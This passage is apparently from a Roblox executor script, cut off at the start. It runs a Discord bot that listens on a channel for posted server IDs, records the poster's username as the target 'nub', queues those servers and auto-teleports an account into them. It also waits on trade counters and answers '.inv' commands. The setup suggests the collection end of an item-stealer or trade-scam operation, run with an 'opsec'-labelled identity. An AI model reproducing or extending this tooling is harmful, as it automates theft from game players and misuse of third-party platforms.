		Headers = { ["Authorization"] = "Bot "..bottoken }
	})
end

if not isfile("jnubs.txt") then writefile("jnubs.txt", "[]") end
if not isfile("nub.txt") then writefile("nub.txt", "nub") end
if not isfile("queue.txt") then writefile("queue.txt", "[]") end

local function readlist(file)
	local ok, t = pcall(function() return HttpService:JSONDecode(readfile(file)) end)
	if ok and type(t) == "table" then return t end
	return {}
end
local function writelist(file, t)
	pcall(function() writefile(file, HttpService:JSONEncode(t)) end)
end
local function inlist(file, value)
	for _, v in ipairs(readlist(file)) do
		if v == value then return true end
	end
	return false
end
local function addtolist(file, value)
	local t = readlist(file)
	for _, v in ipairs(t) do if v == value then return end end
	table.insert(t, value)
	writelist(file, t)
end

function playerleft()
	local target = readfile("nub.txt")
	for _, nub in pairs(Players:GetChildren()) do
		if nub.Name == target then return false end
	end
	return true
end
local function readytojoin()
	return tradesd >= tradesbeforenext or playerleft()
end

local teleporting = false
local lastMessageId = nil
local currentTarget = nil

local function fetchMessages(afterId)
	local url = "https://discord.com/api/v10/channels/"..chanelid.."/messages?limit=50"
	if afterId then url = url.."&after="..afterId end
	local ok, response = pcall(request, {
		Url = url, Method = "GET",
		Headers = { ["Authorization"] = "Bot "..bottoken }
	})
	if ok and response and response.StatusCode == 200 then
		local ok2, decoded = pcall(function() return HttpService:JSONDecode(response.Body) end)
		if ok2 and type(decoded) == "table" then return decoded end
	end
	return {}
end

local function processJoinMessage(messageData)
	if not messageData or not messageData.author then return end
	if messageData.channel_id and messageData.channel_id ~= chanelid then return end
	local content = messageData.content or ""
	local placeId, jobId = string.match(content, "(%d+),%s*'([^']+)'")
	if not (placeId and jobId) then
		placeId, jobId = string.match(content, 'TeleportToPlaceInstance%s*%(%s*"(%d+)"%s*,%s*"([^"]+)"')
	end
	if not (placeId and jobId) then return end
	if not joinGames[tonumber(placeId)] then return end

	task.spawn(function() react(messageData.id, "✅") end)
	writefile("nub.txt", messageData.author.username)

	if inlist("jnubs.txt", messageData.id) then return end
	if jobId == game.JobId then return end

	if teleporting then
		teleportTo(placeId, jobId, messageData.id)
		return
	end

	local q = readlist("queue.txt")
	for _, j in ipairs(q) do
		if j.msgid == messageData.id then return end
	end
	table.insert(q, { placeId = placeId, jobId = jobId, msgid = messageData.id, author = messageData.author.username })
	writelist("queue.txt", q)
end

local function checkMessagesWhileTeleporting()
	while teleporting do
		local msgs = fetchMessages(lastMessageId)
		for i = #msgs, 1, -1 do processJoinMessage(msgs[i]) end
		if msgs[1] then lastMessageId = msgs[1].id end
		task.wait(1)
	end
end

function teleportTo(placeId, jobId, msgid)
	currentTarget = { placeId = tonumber(placeId), jobId = jobId, msgid = msgid }
	if teleporting then return end
	teleporting = true
	task.spawn(checkMessagesWhileTeleporting)
	task.spawn(function()
		local failed = false
		local conn = TeleportService.TeleportInitFailed:Connect(function(player)
			if player == LocalPlayer then failed = true end
		end)
		while teleporting do
			local target = currentTarget
			failed = false
			pcall(function()
				TeleportService:TeleportToPlaceInstance(target.placeId, target.jobId, LocalPlayer)
			end)
			if target.msgid then addtolist("jnubs.txt", target.msgid) end
			local t = 0
			while t < 5 and not failed and currentTarget == target do
				task.wait(0.5)
				t = t + 0.5
			end
			if currentTarget == target then task.wait(2) end
		end
		if conn then conn:Disconnect() end
	end)
end

local socket
local sequenceNumber
local sessionId
local resumeUrl
local shouldResume = false
local connectionId = 0
local readyConnId = 0
local helloConnId = 0

function sendPayload(op, d)
	if not socket then return end
	pcall(function()
		socket:Send(HttpService:JSONEncode({ op = op, d = d }))
	end)
end

local function connectgateway()
	connectionId = connectionId + 1
	local myId = connectionId
	local url = "wss://gateway.discord.gg/?v=10&encoding=json"
	if shouldResume and resumeUrl then
		url = resumeUrl .. "/?v=10&encoding=json"
	end

	print("[gateway] connecting (gen "..myId..")")
	socket = WebSocket.connect(url)

	if not socket then
		warn("[gateway] connect returned nil, retrying")
		task.wait(5 + math.random() * 5)
		if connectionId == myId then connectgateway() end
		return
	end

	socket.OnMessage:Connect(function(msg)
		if connectionId ~= myId then return end
		local data = HttpService:JSONDecode(msg)
		if data.s then sequenceNumber = data.s end

		if data.op == 10 then
			helloConnId = myId
			local heartbeatInterval = data.d.heartbeat_interval / 1000
			if shouldResume and sessionId and sequenceNumber then
				sendPayload(6, { token = bottoken, session_id = sessionId, seq = sequenceNumber })
			else
				sendPayload(2, {
					token = bottoken, intents = 33280,
					properties = { os = "linux", browser = "opsec", device = "desktop" }
				})
			end
			task.spawn(function()
				while connectionId == myId and socket do
					task.wait(heartbeatInterval)
					if connectionId ~= myId then break end
					sendPayload(1, sequenceNumber)
				end
			end)
		end

		if data.op == 0 and data.t == "READY" then
			sessionId = data.d.session_id
			resumeUrl = data.d.resume_gateway_url
			shouldResume = true
			readyConnId = myId
			print("[gateway] connected (READY)")
		end

		if data.op == 0 and data.t == "RESUMED" then
			readyConnId = myId
			print("[gateway] session resumed")
		end

		if data.op == 7 then
			shouldResume = true
			pcall(function() if socket then socket:Close() end end)
			return
		end

		if data.op == 9 then
			shouldResume = (data.d == true)
			if not shouldResume then sessionId = nil end
			task.wait(math.random(1, 5))
			pcall(function() if socket then socket:Close() end end)
			return
		end

		if data.op == 0 and data.t == "MESSAGE_CREATE" then
			local messageData = data.d
			if messageData.channel_id == chanelid then
				lastMessageId = messageData.id
				if messageData.content == ".inv" then
					task.spawn(function() react(messageData.id, "✅") end)
					task.spawn(inv)
				elseif messageData.content == ".invf" then
					task.spawn(function() react(messageData.id, "✅") end)
					task.spawn(invf)
				end
				processJoinMessage(messageData)
			end
		end
	end)

	print("[gateway] socket open, waiting for handshake")

	socket.OnClose:Connect(function()
		if connectionId ~= myId then return end
		warn("[gateway] closed, reconnecting")
		socket = nil
		if sessionId and sequenceNumber then shouldResume = true end
		task.wait(5 + math.random() * 5)
		if connectionId == myId then connectgateway() end
	end)

	task.spawn(function()
		task.wait(6)
		if connectionId == myId and helloConnId ~= myId then
			warn("[gateway] no HELLO (dead socket), retrying now")
			pcall(function() if socket then socket:Close() end end)
			if connectionId == myId then
				socket = nil
				connectgateway()
			end
			return
		end
		if connectionId ~= myId then return end
		task.wait(8)
		if connectionId == myId and readyConnId ~= myId then
			warn("[gateway] HELLO but no READY (rate limited?), backing off")
			pcall(function() if socket then socket:Close() end end)
			task.wait(3 + math.random() * 4)
			if connectionId == myId then
				socket = nil
				connectgateway()
			end
		end
	end)
end

task.spawn(function()
	while true do
		task.wait(1)
		if not teleporting and not tradeBusy and readytojoin() then
			local q = readlist("queue.txt")
			if #q > 0 then
				local job = table.remove(q, 1)
				writelist("queue.txt", q)
				if job and job.msgid and not inlist("jnubs.txt", job.msgid) and job.jobId ~= game.JobId then
					teleportTo(job.placeId, job.jobId, job.msgid)
				end
			end
		end
	end
end)

connectgateway()

print(tick() - a)
